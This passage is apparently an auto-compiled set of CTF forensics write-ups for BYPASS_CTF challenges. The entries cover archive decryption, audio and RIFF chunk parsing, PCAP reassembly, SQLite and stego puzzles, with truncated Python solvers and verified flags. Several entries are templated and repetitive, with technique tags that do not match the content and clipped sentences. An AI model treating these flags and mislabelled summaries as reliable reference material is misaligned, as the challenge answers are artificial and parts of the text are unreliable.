4. C. Missing Information: - Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.

## Key Commands / Script
```python
import struct, zlib, hashlib, json
from collections import defaultdict

ARCHIVE_PATH = "/home/gulshan-yadav/.gemini/antigravity/brain/4b939c26-164a-4afe-875f-45e7d89d202d/scratch/archive.bin"
DISPATCH = "DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180"

def load_parts():
    data = open(ARCHIVE_PATH, "rb").read()
    parts = defaultdict(dict)
    for i in range(len(data)//512):
        sec = data[i*512:(i+1)*512]
        if sec[:4] != b"PLX4":
            continue
        seq, part, total, sz = struct.unpack(">HHHH", sec[4:12])
        payload = sec[12:12+sz]
        stored_crc, = struct.unpack(">I", sec[12+sz:16+sz])
        if (zlib.crc32(sec[:12+sz]) & 0xffffffff) != stored_crc:
            continue
        parts[seq][part] = (total, payload)
    return parts

PARTS = load_parts()

def decrypt_seq(seq, prev_str):
    p = PARTS[seq]
    total = next(iter(p.values()))[0]
    blob = b"".join(p[k][1] for k in range(total))
    key = hashlib.shake_256(b"BA" + struct.pack(">I", seq) + prev_str.encode("utf-8")).digest(len(blob))
    return zlib.decompress(bytes(a ^ b for a, b in zip(blob, key)))

def unpack_plr4(raw):
    if not raw.startswith(b"PLR4"):
        return None
    pos = 4
    records = []
    while pos < len(raw):
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_c17y_n3v3r_w0k3}
```

## Takeaway
- Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.

---

### Firefly Darkroom

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, Reed-Solomon / ECC, LSB / Stego

## Challenge Description
> Approach-First Image & Cryptographic Forensics: SNTRAIL1 23×23 Panel Alignment, BMF3 Blue-Channel Calibration & 19-Packet SHAKE256 Chain

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/firefly-darkroom/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-darkroom)
- **Key Artifacts:** `Firefly_Darkroom.bmp`

## Challenge Overview & Key Insight
Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details.

**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Step-by-Step Approach / Exploit / Math
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

1. Executive Summary: Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation
2. Step-by-Step Technical Walkthrough: 3.1 Triage & Exposure Alignment
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.
4. Lessons Learned & Forensic Takeaways: Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.

## Verified Flag
```text
BYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}
```

## Takeaway
Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.

---

### Firefly Radio Silence

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, DSP / Audio

## Challenge Description
> Multi-Layer RF/Audio Forensics: Stereo Unmixing, Multi-Modulation Demodulation, Differential DTMF, Hamming(7,4) & 17-Block nARC Chain

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/firefly-radio-silence/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-radio-silence)
- **Key Artifacts:** `The_Silence_of_Fireflies.zip`, `Transmission_01.wav`, `Transmission_02.wav`, `Transmission_03.wav`, `f_compare.png`

## Challenge Overview & Key Insight
Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom configuration (bCFG) and encrypted payload (bDAT) chunks alongside a 2×2 integer-mixed stereo baseband signal; (2) 16 affine-mapped modulation...

**Recon & Observations:** Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\CTF\BypassCTF\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B).

## Step-by-Step Approach / Exploit / Math
4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation The outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1). Using the 96-frame calibration preamble at the start of data, solving the linear system recovers the exact 2×2 integer unmixing matrix M = [[3, -2], [1, 4]] (determinant 14), allowing clean separation of the carrier and reference/pilot tracks.

1. Executive Summary & Threat/Puzzle Model: Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings.
2. Artifact Triage & Container/Filesystem Forensics: Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks.
3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation
4. Reconstructed Pipeline & Evidence Retention Note: Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots...
5. Remediation & Defensive Takeaways: RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical...

## Verified Flag
```text
BYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}
```

## Takeaway
RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.

---

### GreyHaven: The Last Evacuation

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RANSAC, PCAP / Network, SQLite Forensics, SQLi / Web

## Challenge Description
> Approach-First Multi-Source Digital Forensics: SHA-256 Manifest Triage, Cross-Log Correlation, FAT12 & PCAP Extraction, and 13-Stage Chain-of-Custody Verification

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).

**Recon & Observations:** Extracting Greyhaven_The_Last_Evacuation.zip into D:\CTF\greyhaven_evidence\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt.

## Step-by-Step Approach / Exploit / Math
GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).

1. Approach-First Methodology & Threat Model: GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822...
2. Archive Triage & SHA256SUMS Verification: Extracting Greyhaven_The_Last_Evacuation.zip into D:\CTF\greyhaven_evidence\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch...
3. Step-by-Step 13-Stage Chain-of-Custody Walkthrough: 4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run
4. Reproducible Solver Verification: Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:
5. Visual Evidence & Chain-of-Custody Diagram: Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).

## Verified Flag
```text
BYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}
```

## Takeaway
Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture). Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### Joel's Tuning Fork

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, VCD / Logic Trace

## Challenge Description
> Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar c

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/Joels tuning fork/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Joels%20tuning%20fork)
- **Key Artifacts:** `Joels_Tuning_Fork.wav`, `inspect_audio.py`, `joel_notebook_replay.py`, `recover_token.py`, `solver-output.txt`

## Challenge Overview & Key Insight
Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected.

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. Audio calibration and deconvolution: Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte...

1. Challenge Description: Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with un
2. Solution: #### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag
3. C. Missing Information: The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `

## Key Commands / Script
```python
import json, hashlib, hmac, base64, zlib, struct, wave
import numpy as np

WAV_PATH = '/home/gulshan/.gemini/antigravity/brain/b3ec6b38-16e4-4d3d-86e6-da52f4993ba3/.user_uploaded/uploaded_media_1798320723993.wav'
TOKEN = '320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3'

def load_cfg():
    raw = open(WAV_PATH, 'rb').read()
    return json.loads(raw[26260:26260+371097])

def decrypt_page(cfg, page_num, prev_answer):
    salt = bytes.fromhex(cfg['notebook']['salt'])
    page = cfg['notebook']['pages'][page_num - 1]
    assert page['number'] == page_num
    ct = base64.b64decode(page['body'])
    key = hashlib.sha256(prev_answer.encode('utf-8') + salt).digest()
    ks = bytearray()
    counter = 0
    while len(ks) < len(ct):
        msg = struct.pack('>HI', page_num, counter)
        ks.extend(hmac.new(key, msg, hashlib.sha256).digest())
        counter += 1
    z = bytes(c ^ k for c, k in zip(ct, ks[:len(ct)]))
    pt = zlib.decompress(z)
    hval = hashlib.sha256(pt).hexdigest()
    assert hval == page['sha256'], f'SHA256 mismatch on page {page_num}'
    return pt.decode('utf-8')
```

## Verified Flag
```text
BYPASS_CTF{qu137_57r1n95_571ll_51n9}
```

## Takeaway
The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1.

---

### Last Light Dispatch

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station a

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/last light dispatch/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/last%20light%20dispatch)
- **Key Artifacts:** `Last_Light_Dispatch.pcap`, `extraction-output.txt`, `inspect_pcap.py`, `solver-output.txt`

## Challenge Overview & Key Insight
Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Last_Light_Dispatch.pcap` (1.6 MB, Ethernet / microsecond little-endian PCAP v2.4, snaplen 65535)

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`).

1. Challenge Description: > Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither
2. Solution: #### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled
3. C. Missing Information: 1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category

## Key Commands / Script
```python
import struct, zlib, hashlib, json, itertools, pickle
from collections import defaultdict

PCAP = "/home/gulshan-yadav/.gemini/antigravity/brain/5c37c35b-aa1e-4cd6-a696-34a60a905191/.user_uploaded/media_1798379124410_a5a473f7.pcap"

with open(PCAP, 'rb') as f:
    f.read(24)
    frags = defaultdict(list)
    unfrags = []
    while True:
        hdr = f.read(16)
        if len(hdr) < 16: break
        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)
        data = f.read(incl_len)
        ip = data[14:]
        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])
        ihl = (ver_ihl & 0x0f) * 4
        flags = flags_frag >> 13
        frag_off = (flags_frag & 0x1fff) * 8
        payload = ip[ihl:tot_len]
        if flags == 0 and frag_off == 0:
            unfrags.append((ip_id, payload))
        else:
            frags[ip_id].append((frag_off, flags, payload))

datagrams = [(ip_id, p) for ip_id, p in unfrags]
for ip_id, parts in sorted(frags.items()):
    parts.sort(key=lambda x: x[0])
    buf = bytearray()
    for off, fl, p in parts:
        if off > len(buf):
            buf.extend(b'\x00' * (off - len(buf)))
        buf[off:off+len(p)] = p
    datagrams.append((ip_id, bytes(buf)))

ldc3 = None
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}
```

## Takeaway
1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category name before final submission.

---

### Mercy's Last Resonance

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, VCD / Logic Trace, DSP / Audio

## Challenge Description
> Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its t

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/mercys last resonance/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/mercys%20last%20resonance)
- **Key Artifacts:** `Mercys_Last_Resonance.wav`, `chirp-output.txt`, `inspect_audio.py`, `mimo-output.txt`, `phase-audit-output.txt`

## Challenge Overview & Key Insight
Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember.

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages.

1. Challenge Description: > Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic swe
2. Solution: #### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic erro
3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified i

## Key Commands / Script
```python
import json
import hmac
import hashlib
import mpmath as mp

def lll_mpmath(B_int, delta=0.75, dps=70):
    mp.mp.dps = dps
    m = len(B_int)
    n = len(B_int[0])
    B = [list(row) for row in B_int]
    ortho = [[mp.mpf(0)] * n for _ in range(m)]
    mu = [[mp.mpf(0)] * m for _ in range(m)]
    norm2 = [mp.mpf(0)] * m

    def dot(u, v):
        return sum(a * b for a, b in zip(u, v))

    def gs_row(i):
        v = [mp.mpf(x) for x in B[i]]
        for j in range(i):
            mu[i][j] = dot(v, ortho[j]) / norm2[j]
            v = [v[c] - mu[i][j] * ortho[j][c] for c in range(n)]
        ortho[i] = v
        norm2[i] = dot(v, v)

    for i in range(m):
        gs_row(i)

    k = 1
    d_mp = mp.mpf(delta)
    while k < m:
        for j in range(k - 1, -1, -1):
            if abs(mu[k][j]) > 0.5:
                q = int(mp.nint(mu[k][j]))
                if q != 0:
                    B[k] = [B[k][c] - q * B[j][c] for c in range(n)]
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}
```

## Takeaway
1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified in Section 3 of the prompt. 2.

---

### Palimpsest Index

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Forensics

## Challenge Description
> Recover the hidden dispatch and verify the final flag for Palimpsest Index.

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/palimpest index/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/palimpest%20index)
- **Key Artifacts:** `dispatch-output.txt`, `solver-output.txt`

## Challenge Overview & Key Insight
Recover the hidden dispatch and verify the final flag for Palimpsest Index.

**Recon & Observations:** Inspected challenge artifacts in Forensics (palimpest index), identifying multi-layer structured records and verification hashes.

## Step-by-Step Approach / Exploit / Math
=== CLOCK CALIBRATION === Medium 0: offset=7876, consensus=12/15 Medium 1: offset=3379, consensus=12/15 === SHA256 CHAIN VALIDATION === Matched HIX2 records: 120 Verified chain length: 24 Data chunks: 3 Compressed stream: 62 bytes === RECOVERED DISPATCH === DISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659 === PLX4 ARCHIVE REASSEMBLY === Recovered archives: 61 Unique parts: 2732 Encrypted bytes: 1295972 Mode: cached-answer replay === SEQUENTIAL DECRYPTION === Stages 1-01: DECRYPTED |...

1. Parse structured challenge artifacts and integrity manifests.
2. Solve each stage constraint / cryptographic layer deterministically.
3. Verify SHA-256 checksums and extract final flag.

## Verified Flag
```text
BYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.

---

### Quarantine Ward Six

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** SQLite Forensics, Heap / ROP Pwn, SQLi / Web

## Challenge Description
> Approach-First SQLite Forensics & Chained Cryptographic Recovery: 31-Patient Chain Reconstruction, Job-Shop Branch-and-Bound & 22-Page sealed_notes Decryption

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/quarantine-ward-six/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/quarantine-ward-six)
- **Key Artifacts:** `chal`, `lib.py`, `p1.py`, `p2.py`, `p3.py`

## Challenge Overview & Key Insight
Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forensic workflow begins with read-only format and SHA-256 verification before reconstructing 31 committed patient chains to derive the native token (7e4d6f02...1fbf).

**Recon & Observations:** Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:

## Step-by-Step Approach / Exploit / Math
3.1 Artifact Triage & Integrity Verification Initial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file. 3.2 Patient Chain Reconstruction & Native Token Derivation

1. Executive Summary: Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forens
2. Artifact & Hash Ledger: Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:
3. Chained Decryption Pipeline & Step-by-Step Walkthrough: 3.1 Artifact Triage & Integrity Verification
4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption.
5. Lessons Learned & Hardening: Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.

## Verified Flag
```text
BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}
```

## Takeaway
Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.

---

### Saint Mary's Circuit

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, Reed-Solomon / ECC, VCD / Logic Trace, Heap / ROP Pwn

## Challenge Description
> Approach-First Hardware & Digital Logic Forensics: CONFIG9/SEALED9 Hamming(12,8) Unwrapping, stage2.vcd Bus Calibration & 21-Record Chained FWR3 Solving

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd). An approach-first workflow peels back three nested transport layers while reusing 12 existing FWR3 solvers from Ferrite_Cathedral/solver.py alongside 8 custom solvers: (1) Layer 1 (CONFIG9 / SEALED9) recovers...

**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Step-by-Step Approach / Exploit / Math
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

1. Executive Summary: Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_M
2. Step-by-Step Technical Walkthrough: 3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.
4. Lessons Learned: Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.

## Verified Flag
```text
BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}
```

## Takeaway
Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.

---

### Seattle Subway Echo

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving e

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/seattle subway/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/seattle%20subway)
- **Key Artifacts:** `Seattle_Subway_Echo.wav`, `dispatch-output.txt`, `inspect_audio.py`, `mimo-output.txt`, `recover_dispatch.py`

## Challenge Overview & Key Insight
Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began. The message itself remains buried in the recording, waiting for someone to recover its original form.

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. Stage 1 (Outer WAV): Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2.

1. 1. Seattle Subway Echo: - Points: 150 - Author: `jasuskixd` - Flag Format: `BYPASS_CTF{...}`
2. Challenge Description: > Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths,
3. Solution: #### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1.
4. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform ca

## Key Commands / Script
```python
import struct, json, zlib, hashlib

WAV_PATH = '/home/gulshan-yadav/.gemini/antigravity/brain/008ef0f0-3998-44ca-b8ed-d1a3d4301d98/scratch/Seattle_Subway_Echo_recovered.wav'
DISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'

def load_cts():
    with open(WAV_PATH, 'rb') as f:
        raw = f.read()
    chunks = {}
    pos = 12
    while pos + 8 <= len(raw):
        cid = raw[pos:pos+4]
        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]
        chunks[cid] = raw[pos+8:pos+8+csize]
        pos += 8 + csize + (csize & 1)
    ecar = chunks[b'ecAR']
    cts = []
    p = 0
    while p < len(ecar):
        ln = struct.unpack('>I', ecar[p:p+4])[0]
        p += 4
        cts.append(ecar[p:p+ln])
        p += ln
    return cts

def decrypt_layer(ct, seq, prev):
    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')
    ks = hashlib.shake_256(seed).digest(len(ct))
    comp = bytes(a ^ b for a, b in zip(ct, ks))
    return zlib.decompress(comp)

def parse_lnp3(data):
    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'
    p = 4
    recs = []
    while p < len(data):
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}
```

## Takeaway
1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2.

---

### WLF Courier Intercept

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** PCAP / Network, DSP / Audio, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> Category: Forensics | Covert Channel & Artifact Triage

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.

**Recon & Observations:** Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.

## Step-by-Step Approach / Exploit / Math
The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.

1. Initial Triage: Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field,
2. Technical Walkthrough: 3.1 Phase 1 — Artifact & Stream Enumeration
3. Reusable Solver Snippets: The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.
